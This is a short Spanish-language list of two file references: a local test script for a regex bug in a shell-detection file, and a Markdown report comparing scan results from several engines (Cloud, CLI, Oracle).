- Prueba del bug regex (v1): `C:\Users\sleyt\AppData\Local\Temp\opencode\shelldetect.cjs`
- Comparación multi-motor (Cloud vs CLI vs Oracle): `scripts/scan_results/COMPARISON.md`
